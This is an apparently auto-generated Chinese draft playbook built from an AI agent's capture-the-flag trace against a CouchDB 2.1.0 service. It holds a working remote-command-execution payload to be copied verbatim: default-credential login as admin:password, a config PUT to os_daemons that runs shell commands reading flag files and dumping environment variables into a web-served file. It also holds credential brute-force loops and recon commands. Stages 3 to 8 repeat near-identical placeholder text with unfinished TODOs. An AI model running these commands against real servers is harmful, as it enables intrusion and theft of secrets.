---
name: draft/web-d655ce
description: TODO 一句话说明「web-d655ce」这类题的解法骨架
when_to_use: TODO 进入信号（看到什么就该想起这条链）
categories: [web]
keywords: [TODO, TODO]
stages: [1. 侦察/指纹, 2. 漏洞验证/PoC, 3. 影响证明/取证, 4. 漏洞验证/PoC（复测 2）, 5. 影响证明/取证（复测 1）, 6. 侦察/指纹（复测 2）, 7. 漏洞验证/PoC（复测 3）, 8. 影响证明/取证（复测 2）]
profile: pentest
source: trace-web-d655ce-deepseek-v4.1-flash-20261115-142347.jsonl
---

> 草稿：由 `scripts/harvest_chain.py` 从 trace 自动生成，覆盖 8 个阶段、12 个动作。
> 补完每个阶段的「判据」和「失败分支」后，把文件从 `chains/_drafts/` 移到 `chains/<方向>/`。

## 触发信号（看到这些就该想起这条链）

- 实测指纹：`Server: CouchDB/2.1.0 (Erlang OTP/17)`
- 实测指纹：`响应字段 version: 2.1.0`
- 侦察动作：`curl -s -i http://host.docker.internal:5984/ --max-time 10; echo; echo ---; curl -s http://host.docker.internal:5984/_all_dbs --max-time 10`

认出产品/版本（看 `Server`/`X-Powered-By` 头、默认页标题、报错页、banner）后，再按下面的阶段打。

## 关键 payload（最后一次利用，原样照抄）

```bash
H=http://host.docker.internal:5984; A="-u admin:password"
curl -s $A -X PUT "$H/_node/nonode@nohost/_config/os_daemons/y" -H 'Content-Type: application/json' -d '"cat /flag.txt /root/flag.txt /home/*/flag.txt > /opt/couchdb/share/www/_f.txt 2>&1; env >> /opt/couchdb/share/www/_f.txt"' -w ' [%{http_code}]\n'
sleep 4
curl -s "$H/_utils/_f.txt"
```

## 判据（怎么知道打成了）

> CouchDB 2.1.0，默认口令 admin:password，通过 _node/nonode@nohost/_config/os_daemons/y 设置 os_daemon 命令执行 `cat /flag.txt > /opt/couchdb/share/www/_f.txt`，随后 GET http://host.docker.internal:5984/_utils/_f.txt 返回 flag{…}

依据：`submit_flag` 的 `arguments.evidence`（模型自己写下的证据）。

## 实测记录（agent 自己的假设与死路）

- **HYPOTHESIS**：CouchDB 2.1.0，默认口令 admin:password，用 os_daemons 配置写文件执行命令读取 /flag.txt
- **RULED OUT**：
  - _temp_view 临时视图被 403 禁用；reduce 内 require 为 undefined（无 child_process）；/_node/_local/_config 不存在，须用 nonode@nohost 全名
- **EVIDENCE**：GET /_utils/_f.txt 返回 flag{…}；submit_flag 返回 CORRECT
- **TODO**：[x] 指纹 CouchDB 2.1.0 [x] 爆破默认凭据 admin:password [x] 确认 _node/nonode@nohost/_config 可写 [x] os_daemons 命令执行读 /flag.txt [x] 提交 flag 并验证 CORRECT

## 1. 侦察/指纹

动作：
- `curl -s -i http://127.0.0.1:5984/ --max-time 10; echo; echo ---; curl -s http://127.0.0.1:5984/_all_dbs --max-time 10`
- `curl -s -i http://host.docker.internal:5984/ --max-time 10; echo; echo ---; curl -s http://host.docker.internal:5984/_all_dbs --max-time 10`

判据：上次实测最后一步返回 `HTTP/1.1 200 OK | X-CouchDB-Body-Time: 0 | X-Couch-Request-ID: d5f51b4187`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 2. 漏洞验证/PoC

动作：
- `cd /challenge/workspace; curl -s -i -X PUT http://host.docker.internal:5984/_users/org.couchdb.user:vulhub -H 'Content-Type: application/…`
- `{"query": "couchdb 2.1.0 CVE-2017-12636", "limit": 4}`
- `H=http://host.docker.internal:5984; for p in /_users /testdb /_replicator; do echo "== PUT $p"; curl -s -X PUT $H$p -H 'Content-Type: app…`
- `H=http://host.docker.internal:5984; for c in admin:password admin:admin admin:vulhub couchdb:couchdb root:root admin:passw0rd; do echo -n…`

判据：上次实测最后一步返回 `admin:password -> 200 | admin:admin -> 401 | admin:vulhub -> 401`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 3. 影响证明/取证

动作：
- `H=http://host.docker.internal:5984; A="-u admin:password"`

判据：上次实测最后一步返回 `{"error":"not_found","reason":"Database does not exist."} | [404] | {"ok":true}`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 4. 漏洞验证/PoC（复测 2）

动作：
- `H=http://host.docker.internal:5984; A="-u admin:password"`

判据：上次实测最后一步返回 `{"error":"not_found","reason":"Database does not exist."} | [404] | {"ok":true}`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 5. 影响证明/取证（复测 1）

动作：
- `H=http://host.docker.internal:5984; A="-u admin:password"`

判据：上次实测最后一步返回 `{"error":"not_found","reason":"Database does not exist."} | [404] | {"ok":true}`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 6. 侦察/指纹（复测 2）

动作：
- `H=http://host.docker.internal:5984; A="-u admin:password"`

判据：上次实测最后一步返回 `{"error":"not_found","reason":"Database does not exist."} | [404] | {"ok":true}`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 7. 漏洞验证/PoC（复测 3）

动作：
- `H=http://host.docker.internal:5984; A="-u admin:password"`

判据：上次实测最后一步返回 `{"error":"not_found","reason":"Database does not exist."} | [404] | {"ok":true}`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么

## 8. 影响证明/取证（复测 2）

动作：
- `H=http://host.docker.internal:5984; A="-u admin:password"`

判据：上次实测最后一步返回 `{"error":"not_found","reason":"Database does not exist."} | [404] | {"ok":true}`；下次看到同类回显再往下打。

失败分支：TODO 不满足判据时回到哪一步、换成什么
